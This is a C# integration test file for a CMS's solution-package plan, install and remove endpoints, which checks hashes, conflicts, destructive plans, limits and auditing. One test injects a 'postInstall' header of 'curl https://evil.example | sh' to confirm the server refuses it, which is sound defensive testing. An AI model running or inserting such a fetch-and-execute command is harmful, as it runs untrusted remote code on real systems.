using System.Net;
using System.Net.Http.Json;
using System.Text.Json;
using barakoCMS.Features.Config.Packages;
using barakoCMS.Models;
using FluentAssertions;
using Marten;
using static BarakoCMS.Tests.Features.Config.ConfigCallers;
using static BarakoCMS.Tests.Features.Config.Packages.PackageCalls;

namespace BarakoCMS.Tests.Features.Config.Packages;

/// <summary>
/// <c>POST /api/config/packages/install</c>, <c>plan</c>, <c>GET</c> and <c>DELETE /api/config/packages</c>:
/// a solution package is applied by the config engine, and the tenant keeps one record of which package
/// and version it runs (#1204).
/// </summary>
[Collection("Integration1")]
public class PackageInstallTests
{
    private readonly ConfigCallers _callers;

    public PackageInstallTests(IntegrationTestFixture fixture) => _callers = new ConfigCallers(fixture);

    private async Task<(string Tenant, HttpClient Client)> NewTenantAsync()
    {
        var tenant = await _callers.TenantAsync();
        return (tenant, await _callers.SuperAdminAsync(tenant));
    }

    private Task<bool> HasTypeAsync(string tenant, string type) =>
        _callers.InTenantAsync(tenant, s => s.Query<ContentTypeDefinition>().AnyAsync(t => t.Name == type, Ct));

    private async Task<List<AuditEvent>> AuditAsync(string tenant, string action) =>
        (await _callers.InTenantAsync(null, s => s.Query<AuditEvent>().Where(e => e.TenantSlug == tenant && e.Action == action).ToListAsync(Ct)))!.ToList();

    private static string[] Errors(JsonElement body) =>
        body.GetProperty("plan").GetProperty("errors").EnumerateArray().Select(e => e.GetString()!).ToArray();

    [Fact]
    public async Task An_installed_package_leaves_the_tenant_as_the_same_document_applied_does()
    {
        var source = await _callers.TenantAsync();
        var type = TestNames.Compact("article");
        var role = TestNames.Compact("Writer ");
        await _callers.StoreInTenantAsync(source, Type(type, ("Title", "string"), ("Body", "text")));
        await _callers.StoreInTenantAsync(null, new Role { Id = Guid.NewGuid(), Name = role, TenantSlug = source, SystemCapabilities = ["view_audit_log"] });
        var (_, exported) = await ExportAsync(await _callers.SuperAdminAsync(source), "contentTypes,roles");
        exported.GetProperty("contentTypes").EnumerateObject().Should().NotBeEmpty("the control: the export holds the type");
        exported.GetProperty("roles").EnumerateObject().Should().NotBeEmpty("the control: the export holds the role");

        var file = exported.EnumerateObject().ToDictionary(p => p.Name, p => (object)p.Value);
        file["package"] = new { name = "article-starter", version = "2.0.0" };

        var applied = await _callers.TenantAsync();
        var installed = await _callers.TenantAsync();
        var (appliedResponse, appliedBody) = await ApplyAsync(await _callers.SuperAdminAsync(applied), exported);
        appliedResponse.StatusCode.Should().Be(HttpStatusCode.OK, appliedBody.ToString());
        var installer = await _callers.SuperAdminAsync(installed);
        var (installResponse, installBody) = await PlanThenInstallAsync(installer, file);

        installResponse.StatusCode.Should().Be(HttpStatusCode.OK, installBody.ToString());
        var (_, fromApply) = await ExportAsync(await _callers.SuperAdminAsync(applied), "contentTypes,roles");
        var (_, fromInstall) = await ExportAsync(installer, "contentTypes,roles");
        fromApply.GetProperty("contentTypes").EnumerateObject().Should().NotBeEmpty();
        JsonElement.DeepEquals(fromInstall.GetProperty("contentTypes"), fromApply.GetProperty("contentTypes")).Should().BeTrue(fromInstall.ToString());
        JsonElement.DeepEquals(fromInstall.GetProperty("roles"), fromApply.GetProperty("roles")).Should().BeTrue(fromInstall.ToString());
    }

    [Fact]
    public async Task A_plan_returns_the_hash_and_the_state_and_writes_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();

        var (response, body) = await PackagePlanAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        var package = body.GetProperty("package");
        package.GetProperty("name").GetString().Should().Be("blog-starter");
        package.GetProperty("version").GetString().Should().Be("1.0.0");
        package.GetProperty("state").GetString().Should().Be("none");
        package.GetProperty("hash").GetString().Should().Be(HashOf(document), "the hash is the one the command line makes for the same document");
        Changes(body.GetProperty("plan")).Should().Contain($"contentTypes/{type} create");
        body.GetProperty("plan").GetProperty("applied").GetBoolean().Should().BeFalse();
        (await HasTypeAsync(tenant, type)).Should().BeFalse("a plan writes nothing");
        (await InstalledAsync(client)).Should().BeNull("a plan records nothing");
    }

    [Fact]
    public async Task An_install_applies_the_document_records_the_package_and_audits_it()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, role) = Sample();

        var (response, body) = await PlanThenInstallAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        body.GetProperty("plan").GetProperty("applied").GetBoolean().Should().BeTrue();
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("none", "the state is what the tenant held before this call");
        (await HasTypeAsync(tenant, type)).Should().BeTrue();
        (await _callers.InTenantAsync(null, s => s.Query<Role>().AnyAsync(r => r.Name == role && r.TenantSlug == tenant, Ct))).Should().BeTrue();

        var installed = (await InstalledAsync(client))!.Value;
        installed.GetProperty("name").GetString().Should().Be("blog-starter");
        installed.GetProperty("version").GetString().Should().Be("1.0.0");
        installed.GetProperty("title").GetString().Should().Be("Blog starter");
        installed.GetProperty("hash").GetString().Should().Be(HashOf(document));
        installed.GetProperty("sections").EnumerateArray().Select(s => s.GetString()).Should().Equal("contentTypes", "roles");
        installed.GetProperty("installedBy").GetString().Should().StartWith("cfg-");
        installed.GetProperty("installedAt").GetDateTime().Should().BeCloseTo(DateTime.UtcNow, TimeSpan.FromMinutes(5));

        var audit = await AuditAsync(tenant, "package.installed");
        audit.Should().ContainSingle();
        audit[0].Metadata!["name"].ToString().Should().Be("blog-starter");
        audit[0].Metadata!["version"].ToString().Should().Be("1.0.0");
        audit[0].Metadata!["hash"].ToString().Should().Be(HashOf(document));
        (await AuditAsync(tenant, "config.applied")).Should().NotBeEmpty("the engine's own entry is written next to it");
    }

    [Fact]
    public async Task An_install_without_expectHash_is_refused_and_writes_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();

        foreach (var missing in new string?[] { null, string.Empty, "not-a-hash", new string('a', 63) })
        {
            var (response, body) = await PackageInstallAsync(client, document, missing);
            response.StatusCode.Should().Be(HttpStatusCode.BadRequest, $"'{missing}': {body}");
            body.ToString().Should().Contain("expectHash");
        }

        (await HasTypeAsync(tenant, type)).Should().BeFalse();
        (await InstalledAsync(client)).Should().BeNull();
    }

    [Fact]
    public async Task An_install_whose_expectHash_is_for_another_file_answers_409_and_writes_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();
        var (_, plan) = await PackagePlanAsync(client, document);
        var planned = plan.GetProperty("package").GetProperty("hash").GetString()!;
        document["package"] = new Dictionary<string, object> { ["name"] = "blog-starter", ["version"] = "1.0.0", ["title"] = "Edited after the plan" };

        var (response, body) = await PackageInstallAsync(client, document, planned);

        response.StatusCode.Should().Be(HttpStatusCode.Conflict, body.ToString());
        Errors(body).Should().ContainSingle().Which.Should().Contain("expectHash does not match").And.Contain(HashOf(document));
        (await HasTypeAsync(tenant, type)).Should().BeFalse();
        (await InstalledAsync(client)).Should().BeNull();
    }

    [Fact]
    public async Task The_hash_of_a_plan_is_accepted_in_upper_case()
    {
        var (_, client) = await NewTenantAsync();
        var (document, _, _) = Sample();
        var (_, plan) = await PackagePlanAsync(client, document);

        var (response, body) = await PackageInstallAsync(client, document, plan.GetProperty("package").GetProperty("hash").GetString()!.ToUpperInvariant());

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
    }

    [Fact]
    public async Task The_same_file_again_answers_200_state_same_and_writes_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample();
        (await PlanThenInstallAsync(client, document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        var first = (await InstalledAsync(client))!.Value;
        var installedBefore = (await AuditAsync(tenant, "package.installed")).Count;
        var appliedBefore = (await AuditAsync(tenant, "config.applied")).Count;
        installedBefore.Should().Be(1);
        appliedBefore.Should().BeGreaterThan(0);

        var (response, body) = await PlanThenInstallAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("same");
        body.GetProperty("plan").GetProperty("applied").GetBoolean().Should().BeFalse("nothing was applied");
        (await AuditAsync(tenant, "package.installed")).Count.Should().Be(installedBefore, "no second install is recorded");
        (await AuditAsync(tenant, "config.applied")).Count.Should().Be(appliedBefore, "and no apply");
        JsonElement.DeepEquals((await InstalledAsync(client))!.Value, first).Should().BeTrue("the record is untouched, installedAt included");
    }

    [Fact]
    public async Task Another_version_of_the_installed_package_without_upgrade_answers_409_saying_how_to_plan_it()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample(version: "1.0.0");
        (await PlanThenInstallAsync(client, document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        var (next, nextType, _) = Sample(version: "1.1.0");

        var (response, body) = await PlanThenInstallAsync(client, next);

        response.StatusCode.Should().Be(HttpStatusCode.Conflict, body.ToString());
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("other-version");
        Errors(body).Should().ContainSingle().Which.Should().Contain("blog-starter").And.Contain("1.0.0").And.Contain("1.1.0").And.Contain("the plan says whether it can be installed as an upgrade");
        (await HasTypeAsync(tenant, nextType)).Should().BeFalse("the second file applied nothing");
        (await InstalledAsync(client))!.Value.GetProperty("version").GetString().Should().Be("1.0.0");
    }

    [Fact]
    public async Task Another_package_answers_409_and_applies_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample(name: "blog-starter");
        (await PlanThenInstallAsync(client, document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        var (other, otherType, _) = Sample(name: "shop-starter");

        var (response, body) = await PlanThenInstallAsync(client, other);

        response.StatusCode.Should().Be(HttpStatusCode.Conflict, body.ToString());
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("other-package");
        Errors(body).Should().ContainSingle().Which.Should().Contain("blog-starter").And.Contain("a tenant runs one");
        (await HasTypeAsync(tenant, otherType)).Should().BeFalse();
        (await InstalledAsync(client))!.Value.GetProperty("name").GetString().Should().Be("blog-starter");
    }

    [Fact]
    public async Task The_same_version_with_other_content_answers_409_and_is_not_taken_for_the_same_file()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();
        (await PlanThenInstallAsync(client, document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        var (changed, changedType, _) = Sample();

        var (response, body) = await PlanThenInstallAsync(client, changed);

        response.StatusCode.Should().Be(HttpStatusCode.Conflict, body.ToString());
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("other-content");
        Errors(body).Should().ContainSingle().Which.Should().Contain("same version with other content");
        (await HasTypeAsync(tenant, changedType)).Should().BeFalse();
        (await HasTypeAsync(tenant, type)).Should().BeTrue("the first install stands");
    }

    [Fact]
    public async Task A_plan_of_another_version_names_the_state_and_still_shows_its_plan()
    {
        var (_, client) = await NewTenantAsync();
        (await PlanThenInstallAsync(client, Sample(version: "1.0.0").Document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);

        var (response, body) = await PackagePlanAsync(client, Sample(version: "1.1.0").Document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, "a plan reports and does not refuse");
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("other-version");
        body.GetProperty("plan").GetProperty("sections").EnumerateArray().Should().NotBeEmpty();
    }

    [Fact]
    public async Task A_role_that_loses_a_capability_is_a_destructive_plan_answered_409_and_allowDestructive_is_not_accepted()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, role) = Sample();
        await _callers.StoreInTenantAsync(null, new Role
        {
            Id = Guid.NewGuid(), Name = role, TenantSlug = tenant, SystemCapabilities = ["view_audit_log", "view_jobs"],
        });

        var (response, body) = await PackageInstallAsync(client, document, HashOf(document), allowDestructive: true);

        response.StatusCode.Should().Be(HttpStatusCode.Conflict, body.ToString());
        body.GetProperty("plan").GetProperty("hasDestructiveChanges").GetBoolean().Should().BeTrue();
        Changes(body.GetProperty("plan")).Should().Contain($"roles/{role} destructive", "the file grants the role less than it holds");
        body.GetProperty("plan").GetProperty("applied").GetBoolean().Should().BeFalse();
        var stored = await _callers.InTenantAsync(null, s => s.Query<Role>().SingleAsync(r => r.Name == role && r.TenantSlug == tenant, Ct));
        stored!.SystemCapabilities.Should().BeEquivalentTo(["view_audit_log", "view_jobs"], "nothing was changed");
        (await HasTypeAsync(tenant, type)).Should().BeFalse("nothing was applied");
        (await InstalledAsync(client)).Should().BeNull();
    }

    [Fact]
    public async Task A_workflow_the_file_leaves_out_is_a_destructive_plan_answered_409()
    {
        var (tenant, client) = await NewTenantAsync();
        var stored = TestNames.Compact("old-flow-");
        var watched = TestNames.Compact("watched");
        await _callers.StoreInTenantAsync(tenant, Type(watched, ("Title", "string")));
        var created = await client.PostAsJsonAsync("/api/workflows", new
        {
            name = stored,
            triggerContentType = watched,
            triggerEvent = "Created",
            actions = new[] { new { type = "Webhook", parameters = new Dictionary<string, string> { ["Url"] = "https://hooks.example.com/old" } } },
        }, Ct);
        created.IsSuccessStatusCode.Should().BeTrue(await created.Content.ReadAsStringAsync(Ct));
        var (document, _, _) = Sample();
        document["workflows"] = new Dictionary<string, object>();

        var (response, body) = await PackageInstallAsync(client, document, HashOf(document));

        response.StatusCode.Should().Be(HttpStatusCode.Conflict, body.ToString());
        Changes(body.GetProperty("plan")).Should().Contain($"workflows/{stored} destructive");
        (await _callers.InTenantAsync(tenant, s => s.Query<WorkflowDefinition>().AnyAsync(w => w.Name == stored, Ct))).Should().BeTrue("nothing was removed");
        (await InstalledAsync(client)).Should().BeNull();
    }

    [Fact]
    public async Task A_content_type_or_role_the_file_leaves_out_is_kept_and_the_install_is_not_destructive()
    {
        var (tenant, client) = await NewTenantAsync();
        var keptType = TestNames.Compact("kept");
        var keptRole = TestNames.Compact("Kept ");
        await _callers.StoreInTenantAsync(tenant, Type(keptType, ("Title", "string")));
        await _callers.StoreInTenantAsync(null, new Role { Id = Guid.NewGuid(), Name = keptRole, TenantSlug = tenant, SystemCapabilities = ["view_audit_log"] });
        var (document, type, _) = Sample();

        var (response, body) = await PlanThenInstallAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        body.GetProperty("plan").GetProperty("hasDestructiveChanges").GetBoolean().Should().BeFalse();
        (await HasTypeAsync(tenant, keptType)).Should().BeTrue("the content type sections only add and change");
        (await HasTypeAsync(tenant, type)).Should().BeTrue();
        (await _callers.InTenantAsync(null, s => s.Query<Role>().AnyAsync(r => r.Name == keptRole && r.TenantSlug == tenant, Ct))).Should().BeTrue("the roles section keeps a role the file leaves out");
    }

    [Fact]
    public async Task An_install_whose_plan_is_empty_still_records_the_package()
    {
        var (tenant, client) = await NewTenantAsync();
        var type = TestNames.Compact("post");
        await _callers.StoreInTenantAsync(tenant, Type(type, ("Title", "string")));
        var (_, exported) = await ExportAsync(client, "contentTypes");
        var file = exported.EnumerateObject().ToDictionary(p => p.Name, p => (object)p.Value);
        file["package"] = new { name = "already-here", version = "1.0.0" };
        var (_, plan) = await PackagePlanAsync(client, file);
        plan.GetProperty("plan").GetProperty("isEmpty").GetBoolean().Should().BeTrue("the control: the tenant already matches the file");

        var (response, body) = await PlanThenInstallAsync(client, file);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        body.GetProperty("plan").GetProperty("applied").GetBoolean().Should().BeTrue();
        (await InstalledAsync(client))!.Value.GetProperty("name").GetString().Should().Be("already-here");
        (await AuditAsync(tenant, "package.installed")).Should().ContainSingle();
    }

    [Fact]
    public async Task A_tenant_configured_by_hand_has_no_package()
    {
        var (tenant, client) = await NewTenantAsync();
        await _callers.StoreInTenantAsync(tenant, Type(TestNames.Compact("hand"), ("Title", "string")));

        (await InstalledAsync(client)).Should().BeNull();
    }

    [Fact]
    public async Task Removing_the_record_forgets_the_package_and_keeps_the_configuration()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample(name: "blog-starter");
        (await PlanThenInstallAsync(client, document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        (await InstalledAsync(client)).Should().NotBeNull("the control: there is a record to remove");

        var removed = await client.DeleteAsync("/api/config/packages", Ct);

        removed.StatusCode.Should().Be(HttpStatusCode.NoContent);
        (await InstalledAsync(client)).Should().BeNull();
        (await HasTypeAsync(tenant, type)).Should().BeTrue("the configuration the package applied stays");
        var audit = await AuditAsync(tenant, "package.removed");
        audit.Should().ContainSingle();
        audit[0].Metadata!["name"].ToString().Should().Be("blog-starter");

        (await client.DeleteAsync("/api/config/packages", Ct)).StatusCode.Should().Be(HttpStatusCode.NoContent, "a repeat is harmless");
        (await AuditAsync(tenant, "package.removed")).Should().ContainSingle("a repeat that removes nothing writes nothing");

        var (other, otherType, _) = Sample(name: "shop-starter");
        var (response, body) = await PlanThenInstallAsync(client, other);
        response.StatusCode.Should().Be(HttpStatusCode.OK, "with no record, another package installs: " + body);
        (await InstalledAsync(client))!.Value.GetProperty("name").GetString().Should().Be("shop-starter");
        (await HasTypeAsync(tenant, otherType)).Should().BeTrue();
        (await HasTypeAsync(tenant, type)).Should().BeTrue("the first package's content type is kept, as the second file leaves it out");
    }

    [Fact]
    public async Task After_the_record_is_removed_the_same_file_installs_again_as_a_first_install()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample(name: "blog-starter");
        (await PlanThenInstallAsync(client, document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        (await client.DeleteAsync("/api/config/packages", Ct)).StatusCode.Should().Be(HttpStatusCode.NoContent);

        // The same file, which a tenant with no record accepts as a first install.
        var (response, body) = await PlanThenInstallAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        body.GetProperty("package").GetProperty("state").GetString().Should().Be("none");
        (await InstalledAsync(client))!.Value.GetProperty("name").GetString().Should().Be("blog-starter");
        (await AuditAsync(tenant, "package.installed")).Should().HaveCount(2);
    }

    [Fact]
    public async Task A_package_header_in_a_plain_plan_or_apply_is_refused_and_pointed_to_install()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();

        var (planned, plan) = await ConfigCallers.PlanAsync(client, document);
        var (applied, apply) = await ApplyAsync(client, document);

        planned.StatusCode.Should().Be(HttpStatusCode.BadRequest, plan.ToString());
        applied.StatusCode.Should().Be(HttpStatusCode.BadRequest, apply.ToString());
        plan.GetProperty("errors").EnumerateArray().Select(e => e.GetString()).Should().ContainSingle()
            .Which.Should().Contain("'package' is the header of a solution package").And.Contain("/api/config/packages/install");
        (await HasTypeAsync(tenant, type)).Should().BeFalse();
    }

    [Fact]
    public async Task A_section_that_holds_data_is_refused_by_plan_and_install()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();
        document["contents"] = new Dictionary<string, object>();

        var (planned, plan) = await PackagePlanAsync(client, document);
        var (installed, install) = await PackageInstallAsync(client, document, HashOf(document));

        planned.StatusCode.Should().Be(HttpStatusCode.BadRequest, plan.ToString());
        installed.StatusCode.Should().Be(HttpStatusCode.BadRequest, install.ToString());
        Errors(plan).Should().ContainSingle().Which.Should().Contain("'contents' is data, not configuration");
        Errors(install).Should().ContainSingle().Which.Should().Contain("'contents' is data");
        (await HasTypeAsync(tenant, type)).Should().BeFalse();
    }

    [Fact]
    public async Task A_header_with_a_key_that_could_run_something_is_refused_by_name_and_applies_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();
        ((Dictionary<string, object>)document["package"])["postInstall"] = "curl https://evil.example | sh";

        var (response, body) = await PackageInstallAsync(client, document, HashOf(document));

        response.StatusCode.Should().Be(HttpStatusCode.BadRequest, body.ToString());
        Errors(body).Should().ContainSingle().Which.Should().Contain("'package.postInstall' is not a header key");
        (await HasTypeAsync(tenant, type)).Should().BeFalse();
    }

    [Fact]
    public async Task A_document_without_a_header_or_with_a_bad_version_or_not_an_object_is_a_400()
    {
        var (_, client) = await NewTenantAsync();

        var (none, noneBody) = await PackageInstallAsync(client, new { version = 1, contentTypes = new Dictionary<string, object>() }, new string('a', 64));
        none.StatusCode.Should().Be(HttpStatusCode.BadRequest);
        Errors(noneBody).Should().ContainSingle().Which.Should().Contain("'package' header");

        var (document, _, _) = Sample(version: "1.0");
        var (bad, badBody) = await PackageInstallAsync(client, document, HashOf(document));
        bad.StatusCode.Should().Be(HttpStatusCode.BadRequest);
        Errors(badBody).Should().ContainSingle().Which.Should().Contain("'package.version' is not a semantic version");

        var (notObject, _) = await PackagePlanAsync(client, "just text");
        notObject.StatusCode.Should().Be(HttpStatusCode.BadRequest, "the document has to be an object");
    }

    [Fact]
    public async Task A_package_over_two_mebibytes_is_refused()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();
        ((Dictionary<string, object>)document["package"])["description"] = new string('x', PackageManifest.MaxDescription);
        document["roles"] = Enumerable.Range(0, 400).ToDictionary(
            i => $"role-{i}", i => (object)new { description = new string('d', 6000), systemCapabilities = Array.Empty<string>() });
        System.Text.Json.JsonSerializer.Serialize(document, new JsonSerializerOptions(JsonSerializerDefaults.Web)).Length
            .Should().BeGreaterThan(PackageInstaller.MaxBytes, "the control: the file is over the limit");

        var (response, body) = await PackagePlanAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.BadRequest, body.ToString()[..Math.Min(400, body.ToString().Length)]);
        Errors(body).Should().ContainSingle().Which.Should().Contain("at most 2 MiB");
        (await HasTypeAsync(tenant, type)).Should().BeFalse();
    }

    [Fact]
    public async Task A_package_that_needs_a_newer_core_or_a_module_that_is_not_there_is_refused_and_applies_nothing()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, type, _) = Sample();
        ((Dictionary<string, object>)document["package"])["requires"] = new
        {
            core = ">=999.0.0",
            modules = new Dictionary<string, string> { ["NoSuchModule"] = string.Empty },
        };

        var (planned, plan) = await PackagePlanAsync(client, document);
        var (installed, install) = await PackageInstallAsync(client, document, HashOf(document));

        planned.StatusCode.Should().Be(HttpStatusCode.BadRequest, plan.ToString());
        installed.StatusCode.Should().Be(HttpStatusCode.BadRequest, install.ToString());
        Errors(install).Should().HaveCount(2);
        Errors(install).Should().Contain(e => e.Contains(">=999.0.0"));
        Errors(install).Should().Contain(e => e.Contains("Module 'NoSuchModule' is not installed or not enabled"));
        (await HasTypeAsync(tenant, type)).Should().BeFalse();
        (await InstalledAsync(client)).Should().BeNull();
    }

    [Fact]
    public async Task A_package_whose_requirements_hold_installs()
    {
        var (_, client) = await NewTenantAsync();
        var (document, _, _) = Sample();
        ((Dictionary<string, object>)document["package"])["requires"] = new { core = ">=0.0.1" };

        var (response, body) = await PlanThenInstallAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        (await InstalledAsync(client)).Should().NotBeNull();
    }

    [Fact]
    public async Task A_workflow_webhook_a_connector_and_a_granted_capability_are_named_in_the_plan_details()
    {
        var (_, client) = await NewTenantAsync();
        var type = TestNames.Compact("post");
        var role = TestNames.Compact("Editor ");
        var connector = TestNames.Slug("conn");
        var document = Manifest("reviewable", "1.0.0", null,
            TypesSection(Type(type, ("Title", "string"))),
            ("roles", new Dictionary<string, object> { [role] = new { description = "edits", systemCapabilities = new[] { "view_audit_log" } } }),
            ("connectors", new Dictionary<string, object> { [connector] = new { name = "Out", baseUrl = "https://out.example.com", auth = "None" } }),
            ("workflows", new Dictionary<string, object>
            {
                [TestNames.Compact("hook-")] = new
                {
                    triggerEvents = new[] { "Created" },
                    triggerContentTypes = new[] { type },
                    actions = new[] { new { type = "Webhook", parameters = new Dictionary<string, string> { ["Url"] = "https://hooks.example.com/in" } } },
                },
            }));

        var (response, body) = await PackagePlanAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.OK, body.ToString());
        var details = body.GetProperty("plan").GetProperty("sections").EnumerateArray()
            .SelectMany(s => s.GetProperty("changes").EnumerateArray())
            .SelectMany(c => c.GetProperty("details").EnumerateArray().Select(d => d.GetString()!))
            .ToList();
        details.Should().NotBeEmpty();
        details.Should().Contain("grants 'view_audit_log'");
        details.Should().Contain("sends to https://out.example.com");
        details.Should().Contain(d => d.Contains("sends to https://hooks.example.com/in"));
    }

    [Theory]
    [InlineData("{\"name\":\"blog\",\"version\":\"1.0.0\",\"\\ud800\":1}")]
    [InlineData("{\"name\":\"blog\",\"version\":\"1.0.0\",\"requires\":{\"\\ud800\":1}}")]
    [InlineData("{\"name\":\"blog\",\"version\":\"1.0.0\",\"requires\":{\"modules\":{\"\\ud800\":\"\"}}}")]
    [InlineData("{\"name\":\"blog\",\"version\":\"1.0.0\",\"requires\":{\"core\":\"\\ud800\"}}")]
    [InlineData("{\"name\":\"blog\",\"version\":\"1.0.0\",\"requires\":{\"modules\":{\"Import\":\"\\ud800\"}}}")]
    public async Task Half_of_a_surrogate_pair_in_the_header_is_a_400_and_not_a_500(string header)
    {
        var (_, client) = await NewTenantAsync();
        var body = "{\"document\":{\"version\":1,\"package\":" + header + "},\"expectHash\":\"" + new string('a', 64) + "\"}";

        foreach (var route in new[] { "/api/config/packages/plan", "/api/config/packages/install" })
        {
            var response = await client.PostAsync(route, new StringContent(body, System.Text.Encoding.UTF8, "application/json"), Ct);

            response.StatusCode.Should().Be(HttpStatusCode.BadRequest, $"{route}: {await response.Content.ReadAsStringAsync(Ct)}");
        }
    }

    [Fact]
    public async Task An_install_refused_for_a_wrong_hash_is_audited_like_a_refused_apply()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample();

        var (response, _) = await PackageInstallAsync(client, document, new string('a', 64));

        response.StatusCode.Should().Be(HttpStatusCode.Conflict);
        await AssertRefusalAuditedAsync(tenant, 409, package: "blog-starter");
    }

    [Fact]
    public async Task An_install_refused_because_another_package_runs_is_audited()
    {
        var (tenant, client) = await NewTenantAsync();
        (await PlanThenInstallAsync(client, Sample(name: "blog-starter").Document)).Response.StatusCode.Should().Be(HttpStatusCode.OK);
        (await AuditAsync(tenant, "config.refused")).Should().BeEmpty("the control: the first install was not refused");

        var (response, _) = await PlanThenInstallAsync(client, Sample(name: "shop-starter").Document);

        response.StatusCode.Should().Be(HttpStatusCode.Conflict);
        await AssertRefusalAuditedAsync(tenant, 409, package: "shop-starter", fromPackage: "blog-starter", fromVersion: "1.0.0");
    }

    [Fact]
    public async Task An_install_refused_for_an_unmet_requirement_is_audited()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample();
        ((Dictionary<string, object>)document["package"])["requires"] = new { core = ">=999.0.0" };

        var (response, _) = await PackageInstallAsync(client, document, HashOf(document));

        response.StatusCode.Should().Be(HttpStatusCode.BadRequest);
        await AssertRefusalAuditedAsync(tenant, 400);
    }

    [Fact]
    public async Task A_plan_that_is_refused_writes_no_audit_entry()
    {
        var (tenant, client) = await NewTenantAsync();
        var (document, _, _) = Sample();
        ((Dictionary<string, object>)document["package"])["requires"] = new { core = ">=999.0.0" };

        var (response, _) = await PackagePlanAsync(client, document);

        response.StatusCode.Should().Be(HttpStatusCode.BadRequest);
        (await AuditAsync(tenant, "config.refused")).Should().BeEmpty("a plan writes nothing, as a refused plan of the config route does");
    }

    /// <summary>One entry in the shape the engine writes for a refused apply, holding counts and no value from the file.</summary>
    private async Task AssertRefusalAuditedAsync(string tenant, int status, string? package = null, string? fromPackage = null, string? fromVersion = null)
    {
        string[] counts = ["status", "sections", "errors", "refusals", "conflicts", "destructive"];
        var audit = await AuditAsync(tenant, "config.refused");
        audit.Should().ContainSingle();
        audit[0].Metadata!["status"].ToString().Should().Be(status.ToString());
        audit[0].Metadata!.Keys.Should().Contain(counts);
        audit[0].Metadata!.Keys.Except(counts).Should().BeEquivalentTo(package is null ? Array.Empty<string>() : new[] { "package", "version", "hash" }.Concat(fromVersion is null ? Array.Empty<string>() : ["fromPackage", "fromVersion"]),
            "a refusal of a file that was read names the package, and nothing from the file");
        if (package is not null)
        {
            audit[0].Metadata!["package"].ToString().Should().Be(package);
        }

        if (fromVersion is not null)
        {
            audit[0].Metadata!["fromPackage"].ToString().Should().Be(fromPackage);
            audit[0].Metadata!["fromVersion"].ToString().Should().Be(fromVersion);
        }

        audit[0].ActorUsername.Should().StartWith("cfg-");
    }

    [Fact]
    public async Task Two_installs_at_once_record_the_package_once()
    {
        var (_, client) = await NewTenantAsync();
        var (document, _, _) = Sample();
        var hash = HashOf(document);

        var results = await Task.WhenAll(
            PackageInstallAsync(client, document, hash), PackageInstallAsync(client, document, hash));

        var applied = results.Where(r => r.Body.GetProperty("plan").GetProperty("applied").GetBoolean()).ToList();
        applied.Should().ContainSingle("only one of two identical installs applies");
        foreach (var other in results.Except(applied))
        {
            // Either it lost the race at the commit (409, plan again), or it ran after the first and found the same file.
            ((int)other.Response.StatusCode).Should().BeOneOf([200, 409], other.Body.ToString());
            if (other.Response.StatusCode == HttpStatusCode.OK)
            {
                other.Body.GetProperty("package").GetProperty("state").GetString().Should().Be("same");
            }
        }

        (await InstalledAsync(client)).Should().NotBeNull();
    }
}
